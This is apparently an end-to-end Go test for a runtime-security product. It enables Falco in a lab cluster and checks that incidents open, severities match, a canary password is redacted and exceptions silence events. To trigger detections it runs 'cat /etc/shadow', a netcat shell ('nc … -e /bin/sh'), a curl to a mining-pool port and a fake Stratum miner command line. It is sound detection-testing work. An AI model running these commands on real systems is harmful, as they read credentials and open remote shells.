//go:build e2e

package e2e

import (
	"fmt"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/Warewave-Technology/olympos/internal/runtimesec"
)

// TestM12RuntimeDetection turns runtime detection on for the lab agent and
// checks the design's acceptance list (docs/design/runtime-security.md ›
// Acceptance and tests): Falco runs in least-privileged mode on both nodes,
// each behaviour opens one incident with the right severity and workload —
// once, although OrbStack's shared kernel shows every event to both Falco
// pods —, a canary in a command line reaches neither the database nor the
// logs nor the alerts, and an exception silences the next event.
func TestM12RuntimeDetection(t *testing.T) {
	if labClusterID == "" {
		t.Skip("needs TestM1EnrollInventoryDiscovery (the enrolled lab cluster)")
	}
	admin := login(t, devAdminOID, "Lab Admin")
	const ns = "rt-e2e"
	canary := "CANARY-rt-e2e-" + strconv.FormatInt(time.Now().Unix(), 36)
	psql := func(sql string) string {
		return strings.TrimSpace(run(t, "kubectl", "-n", "olympos", "exec", "statefulset/olympos-postgresql", "--",
			"psql", "-U", "olympos", "-d", "olympos", "-At", "-c", sql))
	}
	// runtime.controlPlane: the lab's two nodes share one kernel, and the
	// test needs a Falco pod on each (the control-plane node too).
	agent := func(enabled bool) {
		run(t, "helm", "upgrade", "olympos-agent", "deploy/helm/olympos-agent", "--namespace", "olympos-system", "--reuse-values",
			"--set", fmt.Sprintf("runtime.enabled=%v", enabled), "--set", "runtime.controlPlane=true", "--wait", "--timeout", "4m")
	}
	t.Cleanup(func() {
		_, _ = runOK(t, "kubectl", "delete", "namespace", ns, "--wait=false")
		agent(false)
	})

	agent(true)
	run(t, "kubectl", "-n", "olympos-runtime", "rollout", "status", "ds/olympos-falco", "--timeout=4m")

	// Both sensors run, with the modern probe and the rule layers.
	var sensors struct{ Sensors []runtimesec.Sensor }
	eventually(t, 3*time.Minute, "both sensors running", func() (bool, string) {
		admin.must("GET", "/security/runtime/sensors?cluster="+labClusterID, nil, &sensors, 200)
		ok := len(sensors.Sensors) == 2
		var states []string
		for _, s := range sensors.Sensors {
			states = append(states, s.Node+":"+s.State+":"+s.Engine)
			ok = ok && s.State == "running" && s.Engine == "modern_bpf" && s.FalcoVersion != ""
		}
		return ok, strings.Join(states, " ")
	})

	// The workloads that misbehave.
	run(t, "kubectl", "create", "namespace", ns)
	for _, p := range [][]string{
		{"bb", "busybox:1.37", "sleep", "3600"},
		{"al", "alpine:3.22", "sleep", "3600"},
		{"cu", "curlimages/curl:8.17.0", "sleep", "3600"},
		{"lis", "busybox:1.37", "sh", "-c", "while true; do nc -l -p 4444; done"},
	} {
		run(t, "kubectl", append([]string{"-n", ns, "run", p[0], "--image=" + p[1], "--restart=Never", "--command", "--"}, p[2:]...)...)
	}
	run(t, "kubectl", "-n", ns, "wait", "--for=condition=Ready", "pod", "--all", "--timeout=3m")
	lisIP := strings.TrimSpace(run(t, "kubectl", "-n", ns, "get", "pod", "lis", "-o", "jsonpath={.status.podIP}"))
	exec := func(pod string, cmd ...string) {
		_, _ = runOK(t, "kubectl", append([]string{"-n", ns, "exec", pod, "--"}, cmd...)...)
	}
	exec("bb", "cat", "/etc/shadow")
	exec("al", "apk", "--version")
	exec("cu", "curl", "-s", "-m", "2", "http://203.0.113.50:3333/")
	exec("bb", "sh", "-c", "true stratum+tcp://pool.example:3333 --pass "+canary)
	exec("bb", "timeout", "3", "nc", lisIP, "4444", "-e", "/bin/sh")

	want := []struct{ rule, pod, severity string }{
		{"Read sensitive file untrusted", "bb", "high"},
		{"Launch Package Management Process in Container", "al", "high"},
		{"Outbound connection to mining pool port", "cu", "high"},
		{"Detect crypto miners using the Stratum protocol", "bb", "critical"},
		{"Redirect STDOUT/STDIN to Network Connection in Container", "bb", "critical"},
	}
	var list struct{ Incidents []runtimesec.Incident }
	find := func(rule, pod string) *runtimesec.Incident {
		for i := range list.Incidents {
			x := &list.Incidents[i]
			if x.Rule == rule && x.Namespace == ns && x.WorkloadKind == "Pod" && x.WorkloadName == pod {
				return x
			}
		}
		return nil
	}
	eventually(t, 3*time.Minute, "an incident per behaviour", func() (bool, string) {
		admin.must("GET", "/security/runtime/incidents?cluster="+labClusterID+"&state=all&limit=1000", nil, &list, 200)
		var missing []string
		for _, w := range want {
			if find(w.rule, w.pod) == nil {
				missing = append(missing, w.rule)
			}
		}
		return len(missing) == 0, "missing: " + strings.Join(missing, ", ")
	})
	// Let a second copy arrive, if one would (both Falco pods saw each event).
	time.Sleep(10 * time.Second)
	admin.must("GET", "/security/runtime/incidents?cluster="+labClusterID+"&state=all&limit=1000", nil, &list, 200)
	for _, w := range want {
		x := find(w.rule, w.pod)
		if x.Severity != w.severity {
			t.Errorf("%s: severity %s, want %s", w.rule, x.Severity, w.severity)
		}
		if w.rule != "Redirect STDOUT/STDIN to Network Connection in Container" && x.EventCount != 1 {
			t.Errorf("%s: %d events for one behaviour (a duplicate from the other node?)", w.rule, x.EventCount)
		}
	}
	stratum := find("Detect crypto miners using the Stratum protocol", "bb")
	if !strings.Contains(stratum.LastCommand, "--pass •••") {
		t.Errorf("stratum command not redacted as expected: %q", stratum.LastCommand)
	}

	// The canary is nowhere: database, server and agent logs, alerts.
	for _, table := range []string{"runtime_events", "runtime_incidents", "outbox", "activity_log", "findings"} {
		if n := psql(fmt.Sprintf(`SELECT count(*) FROM %s t WHERE t::text LIKE '%%%s%%'`, table, canary)); n != "0" {
			t.Errorf("the canary is in %s (%s rows)", table, n)
		}
	}
	for _, d := range [][]string{{"olympos", "deploy/olympos"}, {"olympos-system", "deploy/olympos-agent"}} {
		if logs := run(t, "kubectl", "-n", d[0], "logs", d[1], "--tail=-1"); strings.Contains(logs, canary) {
			t.Errorf("the canary is in the logs of %s", d[1])
		}
	}
	// One alert per Critical or High incident, without any command line.
	alerts := psql(`SELECT count(*) FROM outbox WHERE event_type = 'runtime.incident_opened' AND payload->'fields'->>'Cluster' = 'lab'`)
	if n, _ := strconv.Atoi(alerts); n < len(want) {
		t.Errorf("%s runtime.incident_opened alerts, want at least %d", alerts, len(want))
	}
	if n := psql(`SELECT count(*) FROM outbox WHERE event_type LIKE 'runtime.%' AND (payload::text LIKE '%stratum%' OR payload::text LIKE '%•••%' OR payload::text LIKE '%/etc/shadow%')`); n != "0" {
		t.Errorf("%s runtime alerts carry a command line", n)
	}

	// An exception silences the next event: it counts the hit, opens nothing.
	shadow := find("Read sensitive file untrusted", "bb")
	var ex struct {
		Exception struct {
			ID string `json:"id"`
		}
	}
	admin.must("POST", "/security/runtime/exceptions", map[string]any{"rule": "Read sensitive file untrusted", "cluster_selector": "all",
		"namespace": ns, "workload_kind": "Pod", "workload_name": "bb", "reason": "e2e: the test reads /etc/shadow on purpose",
		"expires_at": time.Now().Add(24 * time.Hour).UTC().Format(time.RFC3339)}, &ex, 201)
	var res struct{ Resolved int }
	admin.must("POST", "/security/runtime/exceptions/"+ex.Exception.ID+"/resolve-covered", nil, &res, 200)
	if res.Resolved != 1 {
		t.Errorf("resolve-covered resolved %d incidents, want 1", res.Resolved)
	}
	exec("bb", "cat", "/etc/shadow")
	eventually(t, 2*time.Minute, "the exception counts the hit", func() (bool, string) {
		h := psql(fmt.Sprintf(`SELECT hits FROM runtime_exceptions WHERE id = '%s'`, ex.Exception.ID))
		return h != "0", "hits " + h
	})
	admin.must("GET", "/security/runtime/incidents?cluster="+labClusterID+"&state=all&limit=1000", nil, &list, 200)
	n := 0
	for _, x := range list.Incidents {
		if x.Rule == shadow.Rule && x.WorkloadName == "bb" && x.Namespace == ns {
			n++
			if x.State != "resolved" || x.EventCount != 1 {
				t.Errorf("after the exception: %+v", x)
			}
		}
	}
	if n != 1 {
		t.Errorf("%d /etc/shadow incidents after the exception, want the resolved one only", n)
	}
}
